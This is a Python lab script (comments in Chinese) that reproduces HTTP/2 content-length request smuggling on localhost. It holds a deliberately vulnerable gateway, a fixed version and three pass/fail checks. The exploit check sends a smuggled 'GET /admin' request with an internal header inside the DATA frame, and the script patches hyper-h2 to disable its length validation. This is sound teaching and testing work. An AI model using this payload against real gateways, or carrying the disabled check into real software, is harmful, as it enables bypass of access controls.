#!/usr/bin/env python3
# H2.CL 伪头走私靶场：HTTP/2 网关复制 content-length、拼接 DATA，后端按 CL 切包
# 用法：python projects/web/lab08-tecl/h2cl_lab.py
# 全部只监听 127.0.0.1 临时端口，不联网。
#
# 说明：Node 内置 http2 服务端（nghttp2）会校验 content-length 与 DATA 长度，
# 会直接 RST/GOAWAY，无法建模易受攻击网关；这里用 hyper-h2 协议状态机
# （只做帧编解码，不做语义校验），与真实网关的「照抄头 + 拼 DATA」行为一致。
import socket
import sys
import threading

import h2.config
import h2.connection
import h2.events
from h2.stream import H2Stream

# hyper-h2 4.x 在接收侧会校验 DATA 长度与 content-length 是否一致
# （不满足就抛 ContentLengthError）。真实网关通常没写这层校验，
# 本靶场为复现「网关照抄 CL、再拼 DATA」的缺口，只在接收侧关闭该校验；
# 修复版网关自己显式校验（见 H2Front._forward 的 vulnerable=False 分支）。
H2Stream._initialize_content_length = lambda self, headers: None

FLAG = b"FLAG{tecl_smuggled}"
SMUGGLED = b"GET /admin HTTP/1.1\r\nX-Internal: 1\r\n\r\n"


def recv_exact(sock, n):
    buf = b""
    while len(buf) < n:
        chunk = sock.recv(n - len(buf))
        if not chunk:
            return None
        buf += chunk
    return buf


def h1_response(path, headers):
    if path == "/admin" and headers.get("x-internal") == "1":
        return b"200 OK", FLAG
    if path == "/":
        return b"200 OK", b"OK"
    return b"404 Not Found", b"not found"


def backend_conn(conn):
    """CL 优先的 HTTP/1.1 后端：Content-Length 说了算。"""
    buf = b""
    try:
        while True:
            data = conn.recv(65536)
            if not data:
                break
            buf += data
            while True:
                hdr_end = buf.find(b"\r\n\r\n")
                if hdr_end < 0:
                    break
                head = buf[:hdr_end].decode("latin1")
                lines = head.split("\r\n")
                parts = lines[0].split(" ")
                method = parts[0] if parts else ""
                path = parts[1] if len(parts) > 1 else ""
                headers = {}
                for line in lines[1:]:
                    if ":" in line:
                        k, v = line.split(":", 1)
                        headers[k.strip().lower()] = v.strip()
                if not method or not path or not path.startswith("/"):
                    conn.close()
                    return
                cl = int(headers.get("content-length", "0") or "0")
                body_end = hdr_end + 4 + cl  # 后端错误地只信 CL
                if len(buf) < body_end:
                    break
                status, body = h1_response(path, headers)
                conn.sendall(
                    b"HTTP/1.1 " + status + b"\r\nContent-Length: "
                    + str(len(body)).encode() + b"\r\n\r\n" + body
                )
                buf = buf[body_end:]
                if not buf:
                    break
    except OSError:
        pass
    finally:
        try:
            conn.close()
        except OSError:
            pass


class Backend:
    def __init__(self):
        self.sock = socket.socket()
        self.sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self.sock.bind(("127.0.0.1", 0))
        self.sock.listen(16)
        self.port = self.sock.getsockname()[1]
        self.thread = threading.Thread(target=self._serve, daemon=True)
        self.thread.start()

    def _serve(self):
        while True:
            try:
                conn, _ = self.sock.accept()
            except OSError:
                return
            threading.Thread(target=backend_conn, args=(conn,), daemon=True).start()

    def close(self):
        self.sock.close()


class H2Front:
    """H2 → H1.1 网关：复制 content-length，并把 DATA 原样拼在后面。"""

    def __init__(self, backend_port, vulnerable):
        self.backend_port = backend_port
        self.vulnerable = vulnerable
        self.sock = socket.socket()
        self.sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self.sock.bind(("127.0.0.1", 0))
        self.sock.listen(16)
        self.port = self.sock.getsockname()[1]
        self.thread = threading.Thread(target=self._serve, daemon=True)
        self.thread.start()

    def _serve(self):
        while True:
            try:
                conn, _ = self.sock.accept()
            except OSError:
                return
            threading.Thread(target=self._stream, args=(conn,), daemon=True).start()

    def _stream(self, conn):
        cfg = h2.config.H2Configuration(client_side=False, header_encoding="utf-8")
        h2c = h2.connection.H2Connection(config=cfg)
        h2c.initiate_connection()
        conn.sendall(h2c.data_to_send())
        streams = {}
        try:
            while True:
                data = conn.recv(65536)
                if not data:
                    return
                try:
                    events = h2c.receive_data(data)
                except Exception:
                    return
                for ev in events:
                    if isinstance(ev, h2.events.RequestReceived):
                        streams[ev.stream_id] = {"headers": dict(ev.headers), "body": b""}
                    elif isinstance(ev, h2.events.DataReceived):
                        streams[ev.stream_id]["body"] += ev.data
                        h2c.acknowledge_received_data(ev.flow_controlled_length, ev.stream_id)
                    elif isinstance(ev, h2.events.StreamEnded):
                        st = streams.pop(ev.stream_id, None)
                        if st is not None:
                            self._forward(h2c, ev.stream_id, st)
                out = h2c.data_to_send()
                if out:
                    conn.sendall(out)
        except OSError:
            return
        finally:
            try:
                conn.close()
            except OSError:
                pass

    def _forward(self, h2c, stream_id, st):
        headers = st["headers"]
        body = st["body"]
        cl_raw = headers.get("content-length")
        # 修复版：H2 没有 CL/TE 歧义，CL 必须等于 DATA 长度，否则 400
        if not self.vulnerable and cl_raw is not None and int(cl_raw) != len(body):
            h2c.send_headers(stream_id, [(":status", "400")], end_stream=False)
            h2c.send_data(stream_id, b"content-length mismatch", end_stream=True)
            return
        method = headers.get(":method", "GET")
        path = headers.get(":path", "/")
        authority = headers.get(":authority", "victim")
        head = f"{method} {path} HTTP/1.1\r\nHost: {authority}\r\n"
        if cl_raw is not None:
            head += f"content-length: {cl_raw}\r\n"
        head += "\r\n"
        acc = b""
        try:
            up = socket.create_connection(("127.0.0.1", self.backend_port), timeout=1)
            up.sendall(head.encode("latin1") + body)
            up.settimeout(0.2)
            while True:
                chunk = up.recv(65536)
                if not chunk:
                    break
                acc += chunk
        except (OSError, socket.timeout):
            pass
        finally:
            try:
                up.close()
            except (OSError, UnboundLocalError):
                pass
        h2c.send_headers(stream_id, [(":status", "200"), ("content-type", "text/plain")])
        h2c.send_data(stream_id, acc, end_stream=True)

    def close(self):
        self.sock.close()


def h2_exchange(port, headers, body, timeout=2.0):
    cfg = h2.config.H2Configuration(client_side=True, header_encoding="utf-8")
    h2c = h2.connection.H2Connection(config=cfg)
    sock = socket.create_connection(("127.0.0.1", port), timeout=timeout)
    sock.settimeout(timeout)
    h2c.initiate_connection()
    sock.sendall(h2c.data_to_send())
    sid = h2c.get_next_available_stream_id()
    h2c.send_headers(sid, headers, end_stream=False)
    h2c.send_data(sid, body, end_stream=True)
    sock.sendall(h2c.data_to_send())
    status, out = None, b""
    try:
        while True:
            data = sock.recv(65536)
            if not data:
                break
            for ev in h2c.receive_data(data):
                if isinstance(ev, h2.events.ResponseReceived):
                    status = dict(ev.headers).get(":status")
                elif isinstance(ev, h2.events.DataReceived):
                    out += ev.data
                    h2c.acknowledge_received_data(ev.flow_controlled_length, ev.stream_id)
                elif isinstance(ev, h2.events.StreamEnded):
                    return status, out
    except (OSError, socket.timeout):
        pass
    finally:
        try:
            sock.close()
        except OSError:
            pass
    return status, out


def h1_exchange(port, payload):
    s = socket.create_connection(("127.0.0.1", port), timeout=1)
    s.settimeout(0.5)
    s.sendall(payload)
    out = b""
    try:
        while True:
            chunk = s.recv(65536)
            if not chunk:
                break
            out += chunk
    except (OSError, socket.timeout):
        pass
    finally:
        s.close()
    return out


def main():
    backend = Backend()
    bp = backend.port
    vuln = H2Front(bp, vulnerable=True)
    safe = H2Front(bp, vulnerable=False)
    failed = 0

    def check(name, ok, detail=""):
        nonlocal failed
        print(f"{'PASS' if ok else 'FAIL'} {name}" + (f" :: {detail}" if detail else ""))
        if not ok:
            failed += 1

    try:
        control = h1_exchange(bp, b"GET /admin HTTP/1.1\r\nHost: victim\r\n\r\n")
        check("v3-control: 直连后端 GET /admin 无内部头被拒",
              b"404" in control and FLAG not in control,
              control.split(b"\r\n")[0].decode("latin1"))

        headers = [
            (":method", "POST"),
            (":path", "/"),
            (":scheme", "http"),
            (":authority", "victim"),
            ("content-length", "0"),
        ]
        status, data = h2_exchange(vuln.port, headers, SMUGGLED)
        check("v3-exploit: H2.CL 伪头走私命中 /admin",
              FLAG in data, f"status={status}")

        status, data = h2_exchange(safe.port, headers, SMUGGLED)
        check("v3-fixed: CL 与 DATA 长度不符被 400 拒绝",
              status == "400" and FLAG not in data, f"status={status}")
    finally:
        vuln.close()
        safe.close()
        backend.close()

    print("WEB_H2CL: PASS (3 断言，全绿)" if failed == 0 else f"WEB_H2CL: FAIL ({failed} 条失败)")
    return 0 if failed == 0 else 1


if __name__ == "__main__":
    sys.stdout.reconfigure(encoding="utf-8")
    sys.exit(main())
